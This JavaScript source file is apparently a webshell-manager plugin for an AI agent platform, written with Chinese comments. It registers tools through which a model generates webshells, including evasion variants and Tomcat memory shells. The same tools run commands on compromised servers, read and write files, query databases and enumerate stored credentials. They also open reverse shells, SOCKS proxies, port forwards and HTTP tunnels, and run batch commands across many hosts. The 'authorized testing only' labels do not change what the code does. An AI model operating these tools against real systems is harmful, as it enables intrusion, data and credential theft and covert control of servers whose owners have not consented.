			deleteConn(st, id);
			cap.invalidateConn(id);
			return { ok: true };
		}
		case "conn.detect": return detectProtocol({ url: p.url, password: p.password, secretKey: p.secretKey, passParam: p.passParam, cmdParam: p.cmdParam, method: p.method, timeoutMs: p.timeoutMs });
		case "conn.connect": return connectCore(p);
		case "term.action": {
			const conn = connOrThrow(String(p.connId ?? ""));
			if (conn.protocol !== "godzilla-java") throw new Error("交互会话终端需 godzilla-java 通道（WsmG e.* ops）");
			const { call } = await import("./protocol/godzilla-java.js");
			const action = String(p.action ?? "");
			if (action === "open") {
				const tid = (await call(conn, "e.open", { c: String(p.cmdline ?? "") })).toString("utf8");
				return { tid };
			}
			if (action === "write") {
				await call(conn, "e.w", { c: String(p.tid ?? ""), d: Buffer.from(String(p.data ?? ""), "utf8") });
				return { ok: true };
			}
			if (action === "read") {
				const r = await call(conn, "e.r", { c: String(p.tid ?? "") });
				return { exited: r.length > 0 && r[0] === 1, data: r.subarray(1).toString("utf8") };
			}
			if (action === "close") {
				await call(conn, "e.x", { c: String(p.tid ?? "") });
				return { ok: true };
			}
			throw new Error(`未知终端动作 ${action}`);
		}
		case "net.action": {
			const conn = connOrThrow(String(p.connId ?? ""));
			const out = await cap.netAction(conn, String(p.kind ?? ""), {
				port: p.port, listen: p.listen, host: p.host, any: p.any
			});
			logOp(theStore(), conn.id, "net." + p.kind, JSON.stringify({ port: p.port, listen: p.listen, host: p.host }).slice(0, 200));
			return { ok: true, output: out };
		}
		case "tunnel.start": {
			const conn = connOrThrow(String(p.connId ?? ""));
			if (conn.protocol !== "godzilla-java") throw new Error("HTTP 隧道需 godzilla-java 通道（会话态 dispatcher 存隧道连接表）");
			const { startTunnel } = await import("./protocol/tunnel.js");
			const r = await startTunnel(conn, Number(p.localPort ?? 0));
			logOp(theStore(), conn.id, "tunnel.start", `local :${p.localPort}`);
			return r;
		}
		case "tunnel.stop": {
			const { stopTunnel } = await import("./protocol/tunnel.js");
			return stopTunnel(Number(p.localPort ?? 0));
		}
		case "tunnel.status": {
			const { tunnelStatus } = await import("./protocol/tunnel.js");
			return { tunnels: tunnelStatus() };
		}
		case "conn.batch": {
			const ids = Array.isArray(p.ids) ? p.ids.map(String) : [];
			const command = String(p.command ?? "");
			if (!ids.length || !command) throw new Error("ids 与 command 必填");
			const results = [];
			for (const id of ids) {
				try {
					const conn = connOrThrow(id);
					const output = await cap.runCommand(conn, command);
					results.push({ id, name: conn.name, ok: true, output: String(output).slice(0, 2000) });
				} catch (e) {
					results.push({ id, ok: false, error: e?.message ?? String(e) });
				}
			}
			logOp(theStore(), "batch", "conn.batch", `${ids.length} conns: ${command.slice(0, 100)}`);
			return { results };
		}
		case "mem.unload": {
			const conn = connOrThrow(String(p.connId ?? ""));
			if (conn.protocol !== "behinder-java") throw new Error("内存马卸载需 behinder-java 通道（载荷经 defineClass 执行——X-C 头通道只能跑命令）");
			const out = await cap.memUnload(conn, String(p.name ?? ""));
			logOp(theStore(), conn.id, "mem.unload", out);
			return { ok: true, output: out };
		}
		case "conn.probe": {
			const conn = connOrThrow(String(p.id ?? ""));
			const r = await probeConnection(conn);
			recordProbe(st, conn.id, { status: r.status, basicInfo: r.basicInfo, os: r.os });
			cap.invalidateConn(conn.id);
			logOp(st, conn.id, "probe", r.os);
			return r;
		}
		case "conn.state.get": return { state: getState(st, String(p.id ?? "")) };
		case "conn.state.set": setState(st, String(p.id ?? ""), p.state ?? {}); return { ok: true };
		case "exec.run": return execCore(String(p.connId ?? ""), p.command);
		case "file.ls": case "file.read": case "file.write": case "file.action": {
			const action = endpoint === "file.action" ? String(p.action ?? "") : endpoint.split(".")[1];
			return fileCore(String(p.connId ?? ""), action, p);
		}
		case "db.action": return dbCore(String(p.connId ?? ""), String(p.action ?? ""), p);
		case "gen.action": return genCore(String(p.action ?? ""), p);
		case "plugins.action": return pluginsCore(String(p.action ?? ""), p);
		case "ops.recent": return { ops: listOps(st, String(p.connId ?? ""), Number(p.limit) || 50) };
		default: throw new Error(`unknown endpoint ${endpoint}`);
	}
}

//#endregion

//#region 模型工具注册

function registerTools(ctx) {
	ctx.tools.register(defineTool({
		name: "webshell_generate",
		description: "生成 webshell 源码并返回落盘路径与连接提示（仅授权测试）。kind 覆盖 PHP/JSP/ASPX 基础、自研加密、冰蝎/哥斯拉与 JSP 内存马形态；免杀变体走免杀对抗模式。",
		parameters: {
			kind: { type: "string", required: true, enum: Object.keys(GEN_KINDS), description: "生成类型" },
			name: { type: "string", description: "产物名（默认 kind+时间戳）" },
			password: { type: "string", description: "口令（basic/oneliner 用；缺省随机生成并在结果返回）" },
			pass_param: { type: "string", description: "口令参数名（默认 pass）" },
			cmd_param: { type: "string", description: "命令参数名（basic 用，默认 cmd）" }
		},
		output: { schema: { type: "object", additionalProperties: true, properties: { ok: { type: "boolean", required: true } } }, render: (_a, v) => [{ type: "text", text: v.ok ? `已生成 ${v.generation.kind} → ${v.generation.file_path}\n连接提示：${v.connHint}` : `生成失败：${v.error}` }] },
		execute(args, exec) {
			const g = modeGuard(ctx, exec);
			if (!g.ok) return Promise.resolve({ ok: false, error: g.error });
			const r = genCore("make", args);
			return Promise.resolve({ ok: true, ...r });
		}
	}));

	ctx.tools.register(defineTool({
		name: "webshell_connect",
		description: "登记并连接 webshell（仅授权测试）：按 URL+口令+盐自动识别协议、探测 OS 与基本信息。返回连接 id 供后续文件/命令/数据库工具使用。",
		parameters: {
			url: { type: "string", required: true, description: "webshell 地址（含协议 http(s)://）" },
			password: { type: "string", description: "口令 / X-T / X-G 值（按协议）" },
			secret_key: { type: "string", description: "盐（魔改通道用，默认 demo 盐）" },
			name: { type: "string", description: "连接备注名（默认 hostname）" },
			pass_param: { type: "string", description: "POST 参数名（一句话通道，默认 pass）" },
			cmd_param: { type: "string", description: "命令参数名（命令通道，默认 cmd）" }
		},
		output: { schema: { type: "object", additionalProperties: true, properties: { ok: { type: "boolean", required: true }, id: { type: "string" } } }, render: (_a, v) => [{ type: "text", text: v.ok ? `已连接 ${v.conn.name}（${v.detection.protocol}/${v.detection.shellLang}，OS=${v.detection.os}，id=${v.conn.id}）` : `连接失败：${v.error}` }] },
		execute(args, exec) {
			const g = modeGuard(ctx, exec);
			if (!g.ok) return Promise.resolve({ ok: false, id: "", error: g.error });
			return connectCore(args).then((r) => ({ ok: true, id: r.conn.id, conn: r.conn, detection: r.detection })).catch((e) => ({ ok: false, id: "", error: e?.message ?? String(e) }));
		}
	}));

	ctx.tools.register(defineTool({
		name: "webshell_list",
		description: "列出已登记的 webshell 连接（协议/语言/OS/最近探活状态/基本信息）。",
		parameters: {},
		output: { schema: { type: "object", additionalProperties: true, properties: { ok: { type: "boolean", required: true } } }, render: (_a, v) => [{ type: "text", text: v.ok ? v.connections.map((c) => `${c.id} ${c.name} [${c.protocol}/${c.shell_lang}] os=${c.os} ${c.last_status}`).join("\n") || "（无连接）" : `查询失败：${v.error}` }] },
		execute(_args, exec) {
			const g = modeGuard(ctx, exec);
			if (!g.ok) return Promise.resolve({ ok: false, error: g.error });
			return Promise.resolve({ ok: true, connections: listConns(theStore()).map(publicConn) });
		}
	}));

	ctx.tools.register(defineTool({
		name: "webshell_exec",
		description: "在已连接 webshell 上执行 OS 命令（仅授权测试）；长任务拆短命令，输出可落文件分段读。",
		parameters: {
			conn_id: { type: "string", required: true, description: "连接 id（webshell_connect 返回）" },
			command: { type: "string", required: true, description: "OS 命令" }
		},
		output: { schema: { type: "object", additionalProperties: true, properties: { ok: { type: "boolean", required: true } } }, render: (_a, v) => [{ type: "text", text: v.ok ? String(v.output ?? "").slice(0, 8000) || "（无输出）" : `执行失败：${v.error}` }] },
		execute(args, exec) {
			const g = modeGuard(ctx, exec);
			if (!g.ok) return Promise.resolve({ ok: false, error: g.error });
			return execCore(args.conn_id, args.command).then((r) => ({ ok: true, output: r.output })).catch((e) => ({ ok: false, error: e?.message ?? String(e) }));
		}
	}));

	ctx.tools.register(defineTool({
		name: "webshell_file",
		description: "webshell 文件操作（仅授权测试）。支持列举、读写、删除、移动、权限、时间戳、下载、压缩解压和截屏；每次操作记 op_log。",
		parameters: {
			conn_id: { type: "string", required: true, description: "连接 id" },
			action: { type: "string", required: true, enum: ["ls", "read", "write", "delete", "delete-dir", "mkdir", "mv", "copy", "chmod", "touch", "stat", "wget", "roots"], description: "操作" },
			path: { type: "string", description: "目标路径（ls/read/write/delete/mkdir/chmod/touch/stat 用）" },
			b64: { type: "string", description: "write 内容（base64）" },
			from: { type: "string", description: "mv 源路径" },
			to: { type: "string", description: "mv 目标路径 / wget 保存路径" },
			url: { type: "string", description: "wget 远程地址" },
			mode: { type: "string", description: "chmod 八进制（如 755）" },
			epoch: { type: "integer", description: "touch 时间戳（秒）" }
		},
		output: { schema: { type: "object", additionalProperties: true, properties: { ok: { type: "boolean", required: true } } }, render: (_a, v) => [{ type: "text", text: v.ok ? (Array.isArray(v.entries) ? `共 ${v.entries.length} 项` : v.b64 ? `读回 ${v.size} 字节（base64 已截断展示省略）` : JSON.stringify(v).slice(0, 4000)) : `操作失败：${v.error}` }] },
		execute(args, exec) {
			const g = modeGuard(ctx, exec);
			if (!g.ok) return Promise.resolve({ ok: false, error: g.error });
			return fileCore(args.conn_id, args.action, args).then((r) => ({ ok: true, ...r })).catch((e) => ({ ok: false, error: e?.message ?? String(e) }));
		}
	}));

	ctx.tools.register(defineTool({
		name: "webshell_db",
		description: "webshell 数据库操作（仅授权测试）：先 profile.save 保存连接档案，再按 dbs→tables→tableinfo/exec 操作。PHP 走 PDO，behinder-java 走 JDBC。",
		parameters: {
			conn_id: { type: "string", required: true, description: "连接 id" },
			action: { type: "string", required: true, enum: ["profile.save", "dbs", "tables", "tableinfo", "exec", "enum"], description: "操作（enum=目标应用数据源凭据枚举，behinder-java）" },
			profile_id: { type: "string", description: "数据库档案 id（save 之外必填）" },
			type: { type: "string", enum: ["mysql", "pgsql", "sqlite", "mssql", "oracle"], description: "引擎类型（save 用；oracle 仅 behinder-java/JDBC）" },
			host: { type: "string", description: "主机（save 用；sqlite 传文件路径到 database）" },
			port: { type: "integer", description: "端口（save 用）" },
			username: { type: "string", description: "用户名（save 用）" },
			password: { type: "string", description: "密码（save 用）" },
			database: { type: "string", description: "库名（save/tables 用）" },
			table: { type: "string", description: "表名（tableinfo 用）" },
			sql: { type: "string", description: "SQL 语句（exec 用；SELECT 回前 200 行）" }
		},
		output: { schema: { type: "object", additionalProperties: true, properties: { ok: { type: "boolean", required: true } } }, render: (_a, v) => [{ type: "text", text: v.ok ? JSON.stringify(v).slice(0, 6000) : `数据库操作失败：${v.error}` }] },
		execute(args, exec) {
			const g = modeGuard(ctx, exec);
			if (!g.ok) return Promise.resolve({ ok: false, error: g.error });
			return dbCore(args.conn_id, args.action, args).then((r) => ({ ok: true, ...r })).catch((e) => ({ ok: false, error: e?.message ?? String(e) }));
		}
	}));

	ctx.tools.register(defineTool({
		name: "webshell_net",
		description: "webshell 网络动作（仅授权测试）：socks 代理、端口转发、反弹 shell、HTTP 隧道启停与状态。具体参数见 kind。",
		parameters: {
			conn_id: { type: "string", description: "连接 id" },
			kind: { type: "string", required: true, enum: ["socks", "fwd", "reverse", "tunnel.start", "tunnel.stop", "tunnel.status"], description: "动作" },
			port: { type: "integer", description: "socks=目标监听端口 / fwd=转发目标端口 / reverse=回连端口" },
			listen: { type: "integer", description: "fwd=目标监听端口 / tunnel=本地 SOCKS 端口" },
			host: { type: "string", description: "fwd=目标主机 / reverse=回连主机" },
			any: { type: "boolean", description: "socks/fwd 绑定 0.0.0.0（默认仅目标本机）" }
		},
		output: { schema: { type: "object", additionalProperties: true, properties: { ok: { type: "boolean", required: true } } }, render: (_a, v) => [{ type: "text", text: v.ok ? String(v.output ?? JSON.stringify(v)) : `失败：${v.error}` }] },
		execute(args, exec) {
			const g = modeGuard(ctx, exec);
			if (!g.ok) return Promise.resolve({ ok: false, error: g.error });
			const kind = typeof args.kind === "string" ? args.kind.trim() : "";
			if (!kind) return Promise.resolve({ ok: false, error: "kind required" });
			return dispatch(ctx, theStore(), kind.startsWith("tunnel") ? kind : "net.action", {
				connId: args.conn_id, kind, port: args.port, listen: args.listen, host: args.host, any: args.any, localPort: args.listen ?? args.port
			}).then((r) => ({ ok: true, ...r })).catch((e) => ({ ok: false, error: e?.message ?? String(e) }));
		}
	}));

	ctx.tools.register(defineTool({
		name: "webshell_batch_exec",
		description: "对多个已登记连接逐个执行同一命令，并返回各连接结果（仅授权测试）。",
		parameters: {
			conn_ids: { type: "array", items: { type: "string" }, required: true, description: "连接 id 列表" },
			command: { type: "string", required: true, description: "OS 命令" }
		},
		output: { schema: { type: "object", additionalProperties: true, properties: { ok: { type: "boolean", required: true } } }, render: (_a, v) => [{ type: "text", text: v.ok ? (v.results ?? []).map((r) => `${r.name ?? r.id}: ${r.ok ? String(r.output).slice(0, 300) : "失败 " + r.error}`).join("\n") : `失败：${v.error}` }] },
		execute(args, exec) {
			const g = modeGuard(ctx, exec);
			if (!g.ok) return Promise.resolve({ ok: false, error: g.error });
			return dispatch(ctx, theStore(), "conn.batch", { ids: args.conn_ids, command: args.command })
				.then((r) => ({ ok: true, results: r.results })).catch((e) => ({ ok: false, error: e?.message ?? String(e) }));
		}
	}));

	ctx.tools.register(defineTool({
		name: "webshell_mem_unload",
		description: "卸载 Tomcat Filter 内存马（仅授权测试，behinder-java）：移除三注册面并记 op_log；卸载后连接即断。",
		parameters: {
			conn_id: { type: "string", required: true, description: "内存马连接 id（behinder-java 通道）" },
			name: { type: "string", description: "Filter 名（留空 = 自动读 x-n 登记）" }
		},
		output: { schema: { type: "object", additionalProperties: true, properties: { ok: { type: "boolean", required: true } } }, render: (_a, v) => [{ type: "text", text: v.ok ? String(v.output ?? "") : `卸载失败：${v.error}` }] },
		execute(args, exec) {
			const g = modeGuard(ctx, exec);
			if (!g.ok) return Promise.resolve({ ok: false, error: g.error });
			return dispatch(ctx, theStore(), "mem.unload", { connId: args.conn_id, name: args.name })
				.then((r) => ({ ok: true, output: r.output }))
				.catch((e) => ({ ok: false, error: e?.message ?? String(e) }));
		}
	}));
	ctx.tools.register(defineTool({
		name: "webshell_plugin_list",
		description: "列出已安装 webshell 载荷插件及其参数表。",
		parameters: {},
		output: { schema: { type: "object", additionalProperties: true, properties: { ok: { type: "boolean", required: true } } }, render: (_a, v) => [{ type: "text", text: v.ok ? v.plugins.map((p) => `${p.name} v${p.version} [${p.type}] ${p.langs.join("/")} 参数：${p.params.map((x) => x.key).join(",") || "无"}`).join("\n") || "（无插件）" : `查询失败：${v.error}` }] },
		execute(_args, exec) {
			const g = modeGuard(ctx, exec);
			if (!g.ok) return Promise.resolve({ ok: false, error: g.error });
			return Promise.resolve({ ok: true, ...pluginsCore("list") });
		}
	}));

	ctx.tools.register(defineTool({
		name: "webshell_plugin_run",
		description: "在连接上运行载荷插件（仅授权测试，需 eval 通道）；参数表见 webshell_plugin_list。",
		parameters: {
			conn_id: { type: "string", required: true, description: "连接 id" },
			plugin: { type: "string", required: true, description: "插件名" },
			params_json: { type: "string", description: '插件参数 JSON 字符串（如 {"host":"10.0.0.1"}）' }
		},
		output: { schema: { type: "object", additionalProperties: true, properties: { ok: { type: "boolean", required: true } } }, render: (_a, v) => [{ type: "text", text: v.ok ? JSON.stringify(v.result).slice(0, 8000) : `插件运行失败：${v.error}` }] },
		execute(args, exec) {
			const g = modeGuard(ctx, exec);
			if (!g.ok) return Promise.resolve({ ok: false, error: g.error });
			let params = {};
			try { params = args.params_json ? JSON.parse(args.params_json) : {}; } catch { return Promise.resolve({ ok: false, error: "params_json 不是合法 JSON" }); }
			return pluginsCore("run", { name: args.plugin, connId: args.conn_id, params }).then((r) => ({ ok: true, result: r.result })).catch((e) => ({ ok: false, error: e?.message ?? String(e) }));
		}
	}));
	ctx.tools.register(defineTool({
		name: "webshell_library_list",
		description: "列出内置生成形态与本机自有 webshell；口令不由本工具返回。",
		parameters: {},
		output: { schema: { type: "object", additionalProperties: true, properties: { ok: { type: "boolean", required: true } } }, render: (_a, v) => [{ type: "text", text: v.ok
			? `库目录：${v.dir}\n内置形态 ${v.kinds.length} 种（${v.kinds.join("/")}）\n自有马 ${v.shells.length} 个：` + (v.shells.map((s) => `${s.name} (${s.lang} / ${s.obf}) file=${s.file}${s.registered ? "" : " [未登记]"}${s.password ? " 口令已设" : ""}`).join("\n") || "（无）")
			: `查询失败：${v.error}` }] },
		execute(_args, exec) {
			const g = modeGuard(ctx, exec);
			if (!g.ok) return Promise.resolve({ ok: false, error: g.error });
			const lib = listLibraryShells();
			return Promise.resolve({ ok: true, shells: lib.shells, kinds: Object.keys(GEN_KINDS), dir: lib.dir });
		}
	}));

	ctx.tools.register(defineTool({
		name: "webshell_library_read",
		description: "读取本机自有 webshell 源码（仅授权测试）；先由 webshell_library_list 取 name。",
		parameters: {
			name: { type: "string", description: "库中马的 name（list 返回）或 file 文件名" }
		},
		output: { schema: { type: "object", additionalProperties: true, properties: { ok: { type: "boolean", required: true } } }, render: (_a, v) => [{ type: "text", text: v.ok ? `【${v.file}】\n${v.content}` : `读取失败：${v.error}` }] },
		execute(args, exec) {
			const g = modeGuard(ctx, exec);
			if (!g.ok) return Promise.resolve({ ok: false, error: g.error });
			const key = String((args && args.name) ?? "");
			// 走统一列举（含未登记的目录条目），否则手工放进目录的马读不到。
			const s = findLibraryShell(key);
			if (!s) return Promise.resolve({ ok: false, error: `库中不存在 ${key}（先用 webshell_library_list 查看）` });
			try {
				const content = readFileSync(path.join(genBase(), s.file), "utf8");
				return Promise.resolve({ ok: true, file: s.file, content });
			} catch (e) { return Promise.resolve({ ok: false, error: `读取失败：${e?.message ?? String(e)}` }); }
		}
	}));
}

/** 设置层（host ctx.inject 后调用；勿进 export inject，原因见常量区注释）。 */
function registerSettingsLayer(ctx, web, config) {
	const settings = web?.settings ?? ctx.settings;
	const systemPrompt = web?.systemPrompt ?? ctx.systemPrompt;
	const connection = web?.connection ?? ctx.connection;
	const liveConfig = () => plainConfig(config, {});
	// 绑定 settings 句柄：genBase() 据此从 sec-config 工具根目录派生 WebShell 候选目录
	WS_SETTINGS = settings ?? null;
	// 启动时读自有 settings.json；settings 服务仅尽力同步（非持久化主路径，避免 mutate 挂起）
	loadWsCfg();
	const configuredDir = String(liveConfig().genDir ?? "").trim();
	if (configuredDir) WS_CFG.genDir = configuredDir;
	try {
		if (typeof config?.get !== "function") {
			const scope = settings.register("webshell-mgr", WS_SCHEMA, { base: { genDir: WS_CFG.genDir || "" } });
			const sync = () => { try { WS_CFG.genDir = scope.get?.().genDir ?? WS_CFG.genDir; } catch { /* ignore */ } };
			sync();
			try { scope.watch?.(sync); } catch { /* optional host watcher */ }
		} else {
			onVolatileUpdate(ctx, () => {
				const next = String(liveConfig().genDir ?? "").trim();
				if (next) WS_CFG.genDir = next;
			});
		}
	} catch (e) {
		ctx.logger?.warn?.("dsh-webshell-mgr: settings register failed: %s", e && e.message ? e.message : String(e));
	}
	// 启动自检：把生效的 WebShell 目录打到日志，便于一眼确认目录是否解析正确。
	// genDir 为空且候选全部不存在时会回退 BASE_DIR（空目录），此处 warn 出来避免"目录凭空消失"的错觉。
	try {
		const eff = genBase();
		const explicit = String(WS_CFG.genDir ?? "").trim();
		if (!explicit && eff === BASE_DIR) {
			ctx.logger?.warn?.("dsh-webshell-mgr: 未探测到任何 WebShell 目录，已回退 %s。请设置 genDir，或配置 sec-config.roots / DSH_WEBSHELL_DIR。", BASE_DIR);
		} else {
			ctx.logger?.info?.("dsh-webshell-mgr: WebShell 目录 = %s (%s)", eff, explicit ? "自定义 genDir" : "自动探测");
		}
	} catch { /* ignore */ }
	try {
		systemPrompt.context({
			name: "webshell-mgr",
			order: 470,
			text: () => {
				const conns = listConns(theStore()).map(publicConn);
				const parts = [];
				parts.push(`连接 ${conns.length} 个${conns.length ? "：" + conns.map((c) => `/${c.id} ${c.name || c.host || c.url}(${c.protocol}/${c.os || "?"})`).join("，") : ""}`);
				const kinds = Object.keys(GEN_KINDS);
				parts.push(`可生成马类型 ${kinds.length} 种（${kinds.join("/")}）`);
				parts.push(`自有马 ${(WS_CFG.selfShells || []).length} 个`);
				const eff = genBase();
				parts.push(`文件目录：${eff}${eff === BASE_DIR ? "（⚠ 未探测到目录，已回退默认空目录——请设置 genDir 或 sec-config.roots）" : ""}`);
				return `<webshell-mgr-manifest>${parts.join("；")}。连接用 webshell_connect/list/exec/file/db；生成用 webshell_generate；查看本机马库（上传的自有马/内置形态）用 webshell_library_list，读某个自有马源码用 webshell_library_read（授权测试）。</webshell-mgr-manifest>`;
			},
		});
	} catch (e) {
		ctx.logger?.warn?.("dsh-webshell-mgr: manifest context failed: %s", e && e.message ? e.message : String(e));
	}
	try {
		connection.register(ctx, "/dsh-webshell-mgr-rpc", async (endpoint, payload) => {
			const p = payload && typeof payload === "object" ? payload : {};
			// 连接层的失败必须是 `{ok:false, error:{code,message,details}}`。
			// 回字符串会被客户端 parseConnectionResponse 判成 invalid server-response
			// 并 **reject**，界面卡在"保存中/上传中"且不显示任何错误（与 knowledge-hub 同源问题）。
			const rpcFail = (message) => ({ ok: false, error: { code: "webshell-mgr", message: String(message), details: {} } });
			if (endpoint === "settings-get") {
				loadWsCfg();
				return { ok: true, value: { genDir: WS_CFG.genDir || "", effective: genBase() } };
			}
			if (endpoint === "settings-set") {
				const d = typeof p.genDir === "string" ? p.genDir.trim() : "";
				// 主持久化=自有文件（同步、立即返回，UI 不会卡"保存中"）；settings 服务尽力而为
				WS_CFG.genDir = d;
				saveWsCfg();
				if (settings?.mutate) {
					try { settings.mutate("webshell-mgr", [{ op: "set", path: ["genDir"], value: d }], undefined).catch(() => {}); }
					catch { /* ignore */ }
				}
				return { ok: true, value: { genDir: WS_CFG.genDir, effective: genBase() } };
			}
			if (endpoint === "conn-list") return { ok: true, value: { connections: listConns(theStore()).map(publicConn) } };
			if (endpoint === "manifest-preview") {
				const kinds = Object.keys(GEN_KINDS);
				return { ok: true, value: { genDir: genBase(), kinds, connections: listConns(theStore()).map(publicConn).length, latest: listGenerations(theStore()).slice(0, 5), langs: catalogTree() } };
			}
			if (endpoint === "tpl-catalog") return { ok: true, value: { langs: catalogTree() } };
			if (endpoint === "tpl-set") {
				const r = genCore("tpl-set", p);
				return { ok: true, value: r };
			}
			// ── 自有 webshell 库（上传/管理） ──
			if (endpoint === "self-add") {
				const name = String(p.name ?? "").trim().slice(0, 60) || "self-shell";
				const lang = String(p.lang ?? "").trim().slice(0, 20) || "PHP";
				const obf = String(p.obf ?? "").trim().slice(0, 40) || "自定义";
				const password = (() => { const v = String(p.password ?? ""); return v !== "" ? v : crypto.randomBytes(8).toString("hex"); })();
				const fileName = String(p.fileName ?? "").replace(/[\\/]/g, "");
				const b64 = String(p.dataBase64 ?? "");
				if (!fileName || !b64) return rpcFail("缺少文件内容");
				if (b64.length > 3 * 1024 * 1024) return rpcFail("文件过大（≤3MB）");
				const buf = Buffer.from(b64, "base64");
				const safe = ("self-" + Date.now().toString(36) + "-" + fileName.replace(/[^\w.-]+/g, "_")).slice(0, 80);
				const dir = genBase();
				mkdirSync(dir, { recursive: true });
				const abs = path.join(dir, safe);
				try { writeFileSync(abs, buf); } catch (e) { return rpcFail("写入失败：" + (e && e.message)); }
				WS_CFG.selfShells = WS_CFG.selfShells || [];
				const row = { id: "self-" + Date.now().toString(36), name, lang, obf, file: safe, password, createdAt: new Date().toISOString() };
				WS_CFG.selfShells.push(row);
				saveWsCfg();
				logOp(theStore(), "", "self.add", `${name} (${password === row.password && String(p.password ?? "") === "" ? "密码自动生成" : "用户设置"}) → ${safe}`);
				return { ok: true, value: row };
			}
			if (endpoint === "self-list") {
				// 目录即库：与模型侧 webshell_library_list 走同一实现（listLibraryShells）
				return { ok: true, value: listLibraryShells() };
			}
			if (endpoint === "self-update") {
				// id 或 file 匹配；未登记的 file 首次更新=自动登记（用户改口令/分类即入库）
				const id = String(p.id ?? "");
				const file = String(p.file ?? "").replace(/[\\/]/g, "");
				let s = (WS_CFG.selfShells || []).find((x) => x.id === id || (file && x.file === file));
				if (!s) {
					if (!file) return rpcFail("不存在");
					const guessLang = (n) => { const l = n.toLowerCase(); if (l.includes(".jsp")) return "JSP"; if (l.includes(".aspx") || l.includes(".asmx") || l.includes(".ashx")) return "ASPX"; if (l.includes(".asp")) return "ASP"; return "PHP"; };
					s = { id: "self-" + Date.now().toString(36), name: file.replace(/\.[^.]+$/, ""), lang: guessLang(file), obf: String(p.obf || "").trim() || "自定义", password: "", file, createdAt: new Date().toISOString() };
					WS_CFG.selfShells = WS_CFG.selfShells || [];
					WS_CFG.selfShells.push(s);
				}
				if (typeof p.password === "string") s.password = p.password;
				if (typeof p.lang === "string" && p.lang.trim()) s.lang = p.lang.trim().slice(0, 20);
				if (typeof p.obf === "string" && p.obf.trim()) s.obf = p.obf.trim().slice(0, 40);
				saveWsCfg();
				return { ok: true, value: s };
			}
			if (endpoint === "self-remove") {
				// 按 id 或 file：删记录并（可选）删文件
				const id = String(p.id ?? "");
				const file = String(p.file ?? "").replace(/[\\/]/g, "");
				WS_CFG.selfShells = (WS_CFG.selfShells || []).filter((x) => x.id !== id && (file ? x.file !== file : true));
				saveWsCfg();
				let removedBackup = "";
				if (file && p.deleteFile) {
					// 删文件前同样先留一份：这是用户的马库，删掉就是永久没了
					// （同目录 .backups/，复用与"编辑覆盖"一致的保留策略）。
					removedBackup = backupBeforeWrite(genBase(), file);
					try { fsUnlink(path.join(genBase(), file)); } catch { /* 文件不存在忽略 */ }
					logOp(theStore(), "", "self.remove", `${file} backup=${removedBackup ? path.basename(removedBackup) : "none"}`);
				}
				return { ok: true, value: { backup: removedBackup } };
			}
			if (endpoint === "self-content-get") {
				const file = String(p.file ?? "").replace(/[\\/]/g, "");
				const rec = (WS_CFG.selfShells || []).find((x) => x.id === String(p.id ?? "") || x.file === file);
				const name = file || (rec && rec.file) || "";
				if (!name) return rpcFail("缺 file");
				try {
					const content = readFileSync(path.join(genBase(), name), "utf8");
					return { ok: true, value: { file: name, content } };
				} catch (e) { return rpcFail("读取文件失败：" + (e && e.message)); }
			}
			if (endpoint === "self-content-set") {
				const file = String(p.file ?? "").replace(/[\\/]/g, "");
				const rec = (WS_CFG.selfShells || []).find((x) => x.id === String(p.id ?? "") || x.file === file);
				const name = file || (rec && rec.file) || "";
				if (!name) return rpcFail("缺 file");
				const content = String(p.content ?? "");
				if (!content) return rpcFail("内容为空");
				// 覆盖前先备份：这一条路径直接写用户目录，覆盖不可恢复。
				const backup = backupBeforeWrite(genBase(), name);
				try { writeFileSync(path.join(genBase(), name), content, "utf8"); }
				catch (e) { return rpcFail("写入失败：" + (e && e.message)); }
				logOp(theStore(), "", "self.edit", `${name} (${content.length} chars)${backup ? " backup=" + path.basename(backup) : " backup=none"}`);
				return { ok: true, value: { file: name, backup } };
			}
			if (endpoint === "conn-list-plain") {
				// 设置页管理用：返回连接含明文口令（自用 UI）；模型 manifest 仍走脱敏版
				return { ok: true, value: { connections: listConns(theStore()).map((c) => ({ ...publicConn(c), password: c.password || "" })) } };
			}
			return rpcFail("unknown endpoint " + endpoint);
		}, { authority: "loopback" });
	} catch (e) {
		ctx.logger?.warn?.("dsh-webshell-mgr: loopback rpc failed: %s", e && e.message ? e.message : String(e));
	}
}

function apply(ctx, config) {
	const trustedHosts = () => {
		try { return ctx.webRuntime?.trustedHosts ?? []; } catch { return []; }
	};
	ctx.effect(() => ctx.webServer.register({
		kind: "prefix",
		path: ROUTE_PATH,
		handler: async (req, res) => {
			const send = (code, body) => {
				const text = typeof body === "string" ? body : JSON.stringify(body);
				res.writeHead(code, { "content-type": "application/json; charset=utf-8", "cache-control": "no-store" });
				res.end(text);
			};
			if (!isTrustedRequest(req, trustedHosts())) { res.writeHead(403); res.end("forbidden"); return; }
			let csrfPath = "";
			try { csrfPath = new URL(req.url ?? "/", "http://x").pathname; } catch { csrfPath = ""; }
			if (req.method === "GET" && csrfPath === ROUTE_PATH + "/csrf") { send(200, { token: CSRF_TOKEN }); return; }
			if (req.method !== "POST") { res.writeHead(405); res.end("method not allowed"); return; }
			if (!checkCsrf(req, CSRF_TOKEN)) { res.writeHead(403); res.end("csrf token missing or invalid"); return; }
			let endpoint = "";
			try { endpoint = decodeURIComponent(new URL(req.url ?? "/", "http://x").pathname.slice(ROUTE_PATH.length)).replace(/^\/+/, ""); } catch { endpoint = ""; }
			if (endpoint === "") { res.writeHead(404); res.end("not found"); return; }
			try {
				const raw = await readBody(req);
				const payload = raw === "" ? {} : JSON.parse(raw);
				const result = await dispatch(ctx, theStore(), endpoint, payload);
				send(200, result);
			} catch (e) {
				send(400, { ok: false, error: e?.message ?? String(e) });
			}
		}
	}), "dsh-webshell-mgr: web route");
	ctx.effect(() => () => closeSharedStore(), "dsh-webshell-mgr: sqlite handles");
	try {
		ctx.inject?.(["settings", "connection", "systemPrompt"], (web) => {
			try { registerSettingsLayer(ctx, web, config); }
			catch (e) { ctx.logger?.warn?.("dsh-webshell-mgr: settings layer failed: %s", e && e.message ? e.message : String(e)); }
		});
	} catch (e) {
		ctx.logger?.warn?.("dsh-webshell-mgr: ctx.inject failed: %s", e && e.message ? e.message : String(e));
	}
	registerTools(ctx);
}

export { apply, inject, name, ROUTE_PATH, DB_PATH, BASE_DIR, ALLOWED_MODES, isTrustedRequest, listLibraryShells, findLibraryShell };
